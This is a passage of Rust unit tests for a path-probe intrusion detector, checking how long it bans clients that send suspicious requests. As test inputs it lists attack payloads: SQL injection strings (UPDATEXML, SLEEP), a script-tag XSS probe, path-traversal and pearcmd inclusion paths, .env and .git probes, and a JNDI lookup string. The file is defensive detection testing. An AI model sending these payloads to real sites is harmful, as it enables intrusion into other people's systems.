            Action::Ban(Duration::from_secs(DEFAULT_QUERY_BAN_SECS))
        );
    }

    #[test]
    fn query_pattern_ban_is_shorter_than_path_ban() {
        let det = PathProbeDetector::new();
        let ban = |p: &str| {
            det.process(&make_http_event("100.64.7.8", p, EventType::HttpRequest))
                .unwrap_or_else(|| panic!("{p} must signal"))
                .suggested_action
        };
        let short = Action::Ban(Duration::from_secs(21_600));
        let long = Action::Ban(Duration::from_secs(259_200));
        // A crawler following a URL planted by an attacker: one hit, 6 h.
        assert_eq!(
            ban("/catalogsearch/result/?q=1%27%20AND%20UPDATEXML(1%2CCONCAT(0x7e%2CVERSION())%2C1)--"),
            short
        );
        assert_eq!(ban("/search?q=%3Cscript%3Ealert(1)%3C/script%3E"), short);
        assert_eq!(
            ban("/index.php?lang=../../usr/local/lib/php/pearcmd"),
            short
        );
        // Probe paths, segments, exact paths and traversal keep 72 h.
        for p in [
            "/wp-login.php",
            "/kontakt/.git/config",
            "/mcp",
            "/icons/../../etc/hosts",
        ] {
            assert_eq!(ban(p), long, "{p}");
        }
        // A path pattern wins over a query pattern in the same request.
        assert_eq!(ban("/.env?id=1%20AND%20SLEEP(5)"), long);

        // with_config keeps one duration for everything unless overridden.
        let det = PathProbeDetector::with_config(vec!["/x".into()], Duration::from_secs(7200))
            .with_extended_matching(vec![], vec!["jndi:".into()], vec![]);
        let e = make_http_event("100.64.7.9", "/?q=${jndi:x}", EventType::HttpRequest);
        assert_eq!(
            det.process(&e).unwrap().suggested_action,
            Action::Ban(Duration::from_secs(7200))
        );
        let det = det.with_query_ban_duration(Duration::from_secs(600));
        assert_eq!(
            det.process(&e).unwrap().suggested_action,
            Action::Ban(Duration::from_secs(600))
        );
    }

    #[test]
    fn percent_decode_handles_edge_cases() {
        assert_eq!(percent_decode("%2e%2E%2f"), "../");
        assert_eq!(percent_decode("%"), "%");
        assert_eq!(percent_decode("%zz%4"), "%zz%4");
        assert_eq!(percent_decode("a%252fb"), "a%2fb");
        // Multi-byte input must not panic.
        let det = PathProbeDetector::new();
        assert!(hit(&det, "/zażółć/gęślą?q=jaźń").is_none());
    }
}
